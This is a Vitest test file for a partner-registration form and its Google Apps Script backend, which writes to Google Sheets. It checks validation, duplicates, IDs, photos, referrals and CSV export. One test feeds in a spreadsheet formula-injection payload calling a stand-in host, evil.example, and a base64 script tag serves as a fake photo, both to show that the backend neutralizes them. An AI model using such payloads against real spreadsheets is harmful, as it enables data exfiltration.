import { fileURLToPath } from 'node:url';
import { beforeEach, describe, expect, it } from 'vitest';
import {
  EMPTY,
  fieldsFor,
  firstInvalidStep,
  parseFormData,
  toSheetFields,
  validateStep,
  type FormData,
} from '../src/lib/partner/form';
import type { PartnerTypeId } from '../src/lib/partner/options';
import { createAppsScript } from './apps-script-emulator';

const CODE = fileURLToPath(new URL('../../../infra/partner-sheets/Code.gs', import.meta.url));
const JPEG = '/9j/4AAQSkZJRgABAQ==';

const base: Partial<FormData> = {
  fullName: 'Ramesh Kumar',
  areas: ['Alpha', 'Greater Noida West'],
  consent: true,
};
const byType: Record<PartnerTypeId, Partial<FormData>> = {
  build: {
    role: 'Contractor',
    works: ['Civil & Masonry', 'Painting'],
    experience: '10+ years',
    workers: '12',
    workBasis: ['Labour only', 'Labour + material'],
    rate: '₹900 per day',
    projectsDone: '25',
    gst: '09ABCDE1234F1Z5',
  },
  home: {
    role: 'Agency',
    businessName: 'CoolFix',
    works: ['AC Repair'],
    experience: '1 to 3 years',
    staff: '4',
    visitTimes: ['Morning', 'Night emergency'],
    visitCharge: '0',
    ownTools: 'Yes',
    ownVehicle: 'No',
  },
  supplier: {
    businessName: 'Setu Traders',
    address: 'Shop 4, Surajpur',
    materials: ['Cement & Concrete', 'Hardware & Tools'],
    sellTypes: ['Retail', 'Bulk / wholesale'],
    delivery: 'Up to 15 km',
    deliveryTime: 'Same day',
    minOrder: '5000',
  },
  equipment: {
    address: 'Yard 2, Kasna',
    equipment: ['JCB & Excavators'],
    machines: '3',
    rentBy: ['Hour', 'Day'],
    rate: 'JCB ₹1,200 per hour',
    operator: 'Included',
    transport: 'Extra charge',
    deposit: '0',
    papers: 'Some machines',
  },
  professional: {
    profession: 'Architect',
    qualification: 'B.Arch',
    coa: 'CA/2015/001',
    experience: '5 to 10 years',
    works: ['Plans & drawings', '3D design'],
    projectTypes: ['Residential'],
    feeBasis: ['Per sq ft', '% of project'],
    email: 'a@example.com',
    portfolio: 'instagram.com/example',
  },
};
const TYPES = Object.keys(byType) as PartnerTypeId[];
const form = (type: PartnerTypeId, mobile: string, extra: Partial<FormData> = {}): FormData => ({
  ...EMPTY,
  ...base,
  ...byType[type],
  partnerType: type,
  mobile,
  ...extra,
});

let app: ReturnType<typeof createAppsScript>;
let secret: string;
let n = 0;
const send = (d: FormData, extra: Record<string, unknown> = {}) =>
  app.post({
    secret,
    submissionKey: `key-${String(++n).padStart(8, '0')}`,
    fields: toSheetFields(d, 'facebook / cpc / gn-500'),
    ...extra,
  });
const regs = () => app.sheet('Partner_Registrations').records();
/** Reads a count from the dashboard by its label. */
const dash = (label: string) => {
  for (const row of app.sheet('Dashboard').cells) {
    const i = (row ?? []).indexOf(label);
    if (i !== -1) return row![i + 1];
  }
};

beforeEach(() => {
  app = createAppsScript(CODE);
  app.gs.setup!();
  secret = app.props.get('SHARED_SECRET')!;
});

describe('form rules', () => {
  it.each(TYPES)('accepts a complete %s form', (type) => {
    expect(firstInvalidStep(form(type, '9876543210'))).toBe(-1);
  });
  it('rejects bad mobile numbers, counts and emails', () => {
    for (const mobile of ['12345', '5876543210', '98765432101', 'abc'])
      expect(validateStep(1, form('build', mobile)).mobile).toBeDefined();
    for (const mobile of ['9876543210', '+91 98765 43210', '09876543210'])
      expect(validateStep(1, form('build', mobile)).mobile).toBeUndefined();
    expect(validateStep(1, form('build', '9876543210', { workers: 'ten' })).workers).toBeDefined();
    expect(
      validateStep(1, form('professional', '9876543210', { email: 'nope' })).email,
    ).toBeDefined();
  });

  // Required / optional / shown-on-condition counts from the agreed field list.
  it.each([
    ['build', 9, 2, 3, { role: 'Worker' }],
    ['home', 11, 1, 3, { role: 'Individual' }],
    ['supplier', 9, 4, 1, { delivery: 'No delivery' }],
    ['equipment', 13, 3, 0, {}],
    ['professional', 10, 6, 1, { profession: 'Consultant' }],
  ] as const)('%s asks exactly the agreed fields', (type, required, optional, extra, least) => {
    const few = fieldsFor(1, form(type, '9876543210', least));
    expect(few.filter((f) => f.required)).toHaveLength(required);
    expect(few.filter((f) => !f.required)).toHaveLength(optional);
    const most = type === 'build' ? { role: 'Company' } : {};
    expect(fieldsFor(1, form(type, '9876543210', most))).toHaveLength(required + optional + extra);
  });

  it('asks the extra questions only after the answers that need them', () => {
    const missing = (t: PartnerTypeId, d: Partial<FormData>) =>
      Object.keys(validateStep(1, form(t, '9876543210', d)));
    expect(missing('build', { role: 'Worker', workers: '' })).toEqual([]);
    expect(missing('build', { role: 'Contractor', workers: '' })).toEqual(['workers']);
    expect(missing('build', { role: 'Company', businessName: '' })).toEqual(['businessName']);
    expect(missing('home', { role: 'Individual', businessName: '', staff: '' })).toEqual([]);
    expect(missing('home', { businessName: '', staff: '' })).toEqual(['businessName', 'staff']);
    expect(missing('supplier', { delivery: 'No delivery', deliveryTime: '' })).toEqual([]);
    expect(missing('supplier', { deliveryTime: '' })).toEqual(['deliveryTime']);
    expect(missing('professional', { coa: '' })).toEqual(['coa']);
    expect(missing('professional', { profession: 'Consultant', coa: '' })).toEqual([]);
  });

  it('requires a segment and consent', () => {
    expect(firstInvalidStep({ ...form('build', '9876543210'), partnerType: '' })).toBe(0);
    expect(firstInvalidStep(form('build', '9876543210', { consent: false }))).toBe(1);
  });
  it('ignores unknown keys, wrong types and options that do not exist', () => {
    const d = parseFormData({ ...form('build', '9876543210'), areas: 'x', evil: 1 });
    expect(d).not.toHaveProperty('evil');
    expect(d.areas).toEqual([]);
    expect(parseFormData({ partnerType: 'individual' }).partnerType).toBe('');
    expect(firstInvalidStep(form('build', '9876543210', { works: ['Astronaut'] }))).toBe(1);
  });
  it('drops answers that belong to another choice', () => {
    const d = form('build', '9876543210', { role: 'Worker', businessName: 'Old' });
    expect(toSheetFields(d, 'x')).toMatchObject({
      Business_Name: '',
      GST_Number: '',
      Team_Size: '',
    });
  });
  it('sends nothing that the script would throw away', () => {
    const accepted = [...(app.gs.CLIENT_FIELDS as unknown as string[]), 'Age_Confirmed', 'Consent'];
    for (const name of Object.keys(toSheetFields(form('build', '9876543210'), 'x')))
      expect(accepted).toContain(name);
  });
});

describe('Google Apps Script', () => {
  it('creates every tab with the agreed columns first', () => {
    const head = app.sheet('Partner_Registrations').cells[0]!;
    expect(head[0]).toBe('Timestamp');
    expect(head[37]).toBe('Remarks');
    for (const t of ['Verification_Records', 'Referral_Tracking', 'Field_Executives', 'Dashboard'])
      expect(app.sheet(t)).toBeDefined();
    expect(app.state.name).toBe('Abhiyantri Setu – Partner Registration CRM');
  });

  it('saves every answer for all five segments, with unique IDs and dashboard counts', () => {
    const replies = TYPES.map((t, i) => send(form(t, `987654321${i}`)));
    expect(replies.every((r) => r.ok)).toBe(true);
    const ids = replies.map((r) => r.registrationId);
    ids.forEach((id, i) => expect(id).toMatch(new RegExp(`^AS-GN-\\d{8}-000${i + 1}$`)));

    const rows = regs();
    expect(rows).toHaveLength(5);
    TYPES.forEach((t, i) => {
      const sent = toSheetFields(form(t, `987654321${i}`), 'facebook / cpc / gn-500');
      for (const [column, value] of Object.entries(sent))
        expect(rows[i]![column], `${t} ${column}`).toBe(value === true ? 'YES' : value);
    });
    expect(rows[0]).toMatchObject({
      Partner_Type: 'Build & Renovate',
      WhatsApp_Number: '9876543210',
      Work_Or_Services: 'Civil & Masonry, Painting',
      Registration_Status: 'REGISTERED',
      Verification_Status: 'PENDING',
    });
    expect(rows[1]).toMatchObject({ Visit_Charge: '0', Staff_Strength: '4' });
    expect(rows[0]!.Timestamp).toBeInstanceOf(Date);

    expect(app.sheet('Verification_Records').records()).toHaveLength(5);
    expect(dash('Total Registrations')).toBe(5);
    for (const row of rows) expect(dash(String(row.Partner_Type))).toBe(1);
    expect(dash('Earlier form')).toBeUndefined();
    expect(dash('Verification Pending')).toBe(5);
    expect(dash('Alpha')).toBe(5);
    expect(dash('Painting')).toBe(1);
  });

  it('checks required answers again on the server', () => {
    const d = toSheetFields(form('home', '9876543210'), 'x');
    const reply = send(form('home', '9876543210'), {
      fields: { ...d, Staff_Strength: '', Own_Tools: '' },
    });
    expect(reply).toMatchObject({
      code: 'VALIDATION',
      fields: { Staff_Strength: 'REQUIRED', Own_Tools: 'REQUIRED' },
    });
  });

  it('adds the new columns to an existing sheet and keeps earlier rows', () => {
    const sheet = app.sheet('Partner_Registrations');
    const at = sheet.cells[0]!.indexOf('You_Are');
    sheet.cells[0] = sheet.cells[0]!.slice(0, at);
    const old = {
      Partner_Type: 'Individual Skilled Professional',
      Full_Name: 'Old Form',
      Mobile_Number: '9876500000',
      PIN_Code: '201310',
      Service_Areas: 'Alpha 1',
      Primary_Category: 'Painter',
      Age_Confirmed: true,
      Consent: true,
    };
    expect(send(form('build', '9876500000'), { fields: old }).ok).toBe(true);
    expect(send(form('home', '9876500001')).ok).toBe(true);
    expect(regs()[0]).toMatchObject({ Full_Name: 'Old Form', Primary_Category: 'Painter' });
    expect(regs()[1]).toMatchObject({ You_Are: 'Agency', Visit_Charge: '0' });
    expect(dash('Earlier form')).toBe(1);
  });

  it('refuses a duplicate mobile number without revealing the first registration', () => {
    send(form('build', '9876543210'));
    const again = send(form('home', '+91 98765-43210'));
    expect(again).toEqual({ ok: false, code: 'DUPLICATE_MOBILE', message: expect.any(String) });
    expect(regs()).toHaveLength(1);
  });

  it('gives the same answer when one form is sent twice', () => {
    const d = form('build', '9876543210');
    const first = send(d, { submissionKey: 'same-key-123' });
    const second = send(d, { submissionKey: 'same-key-123' });
    expect(second).toMatchObject({ ok: true, repeat: true, registrationId: first.registrationId });
    expect(regs()).toHaveLength(1);
  });

  it('never reuses an ID after a row is deleted', () => {
    send(form('build', '9876543210'));
    send(form('build', '9876543211'));
    app.sheet('Partner_Registrations').cells.pop();
    expect(send(form('build', '9876543212')).registrationId).toMatch(/-0003$/);
  });

  it('stores formula-like text as plain text', () => {
    const attack = '=IMPORTXML("http://evil.example","//a")';
    send(form('build', '9876543210', { fullName: attack, rate: '+1+1', toldBy: '@SUM(1)' }));
    expect(regs()[0]).toMatchObject({
      Full_Name: attack,
      Rate_Or_Fee: '+1+1',
      Told_By: '@SUM(1)',
    });
    // The CSV escapes it again, because Excel would run it.
    expect(app.gs.csvCell_!(attack)).toMatch(/^"'=IMPORTXML/);
  });

  it('refuses a wrong secret, bad JSON, missing details and ignores internal columns', () => {
    const d = form('build', '9876543210');
    expect(send(d, { secret: 'wrong' }).code).toBe('UNAUTHORIZED');
    expect(send(d, { secret: '' }).code).toBe('UNAUTHORIZED');
    expect(app.post('not json').code).toBe('BAD_REQUEST');
    const bad = send(d, {
      fields: { ...toSheetFields(d, 'x'), Mobile_Number: '1', Consent: false },
    });
    expect(bad).toMatchObject({
      code: 'VALIDATION',
      fields: { Mobile_Number: 'INVALID', Consent: 'REQUIRED' },
    });
    expect(regs()).toHaveLength(0);
    send(d, {
      fields: { ...toSheetFields(d, 'x'), Verification_Status: 'VERIFIED', Partner_ID: 'X' },
    });
    expect(regs()[0]).toMatchObject({ Verification_Status: 'PENDING', Partner_ID: '' });
  });

  it('reports BUSY when the lock is taken or the form is flooded', () => {
    app.state.locked = true;
    expect(send(form('build', '9876543210')).code).toBe('BUSY');
    app.state.locked = false;
    let last: Record<string, unknown> = {};
    for (let i = 0; i < 61; i++) last = app.post({ secret, fields: {} });
    expect(last.code).toBe('BUSY');
  });

  it('saves photos to Drive, and keeps the registration when Drive fails', () => {
    const photos = [
      { kind: 'profile', data: JPEG },
      { kind: 'work', data: JPEG },
      { kind: 'work', data: 'PHNjcmlwdD4=' },
    ];
    expect(send(form('build', '9876543210'), { photos })).toMatchObject({ photosSaved: 2 });
    expect(regs()[0]!.Profile_Photo).toMatch(/^https:/);
    expect(regs()[0]!.Portfolio_Links).toMatch(/^https:/);
    app.state.driveBroken = true;
    expect(send(form('build', '9876543211'), { photos })).toMatchObject({
      ok: true,
      photosSaved: 0,
    });
    expect(regs()).toHaveLength(2);
  });

  it('tracks referrals and carries an approval through every tab', () => {
    app.gs.appendRecord_!(app.sheet('Field_Executives'), {
      Executive_ID: 'EX01',
      Executive_Name: 'Naveen',
      Mobile: '9811111111',
    });
    const { registrationId } = send(form('build', '9876543210', { referral: 'ex01' }));
    expect(app.sheet('Referral_Tracking').records()[0]).toMatchObject({
      Referral_ID: 'ex01',
      Referrer_Name: 'Naveen',
      Referred_Partner_ID: registrationId,
      Verification_Status: 'PENDING',
    });

    // What happens when a team member picks APPROVED in Final_Approval.
    const ver = app.sheet('Verification_Records');
    const col = ver.cells[0]!.indexOf('Final_Approval') + 1;
    const cell = ver.getRange(2, col) as { setValue: (v: string) => void };
    cell.setValue('APPROVED');
    app.gs.onEdit!({ range: cell });

    expect(regs()[0]).toMatchObject({
      Verification_Status: 'VERIFIED',
      Partner_ID: 'AS-PTR-00001',
    });
    expect(ver.records()[0]).toMatchObject({ Partner_ID: 'AS-PTR-00001' });
    expect(ver.records()[0]!.Approval_Date).toBeInstanceOf(Date);
    expect(app.sheet('Referral_Tracking').records()[0]).toMatchObject({
      Referred_Partner_ID: 'AS-PTR-00001',
      Verification_Status: 'VERIFIED',
    });
    expect(dash('Verified Partners')).toBe(1);
    expect(dash('Verification Pending')).toBe(0);
  });

  it('exports CSV and shows nothing about registrations to the public', () => {
    send(form('build', '9876543210'));
    app.gs.exportCsv!();
    expect(app.files.at(-1)!.name).toMatch(/\.csv$/);
    expect(app.alerts.at(-1)).toMatch(/^1 rows exported/);
    const pub = (app.gs.doGet!({}) as { text: string }).text;
    expect(Object.keys(JSON.parse(pub))).toEqual(['ok', 'service', 'version']);
  });
});
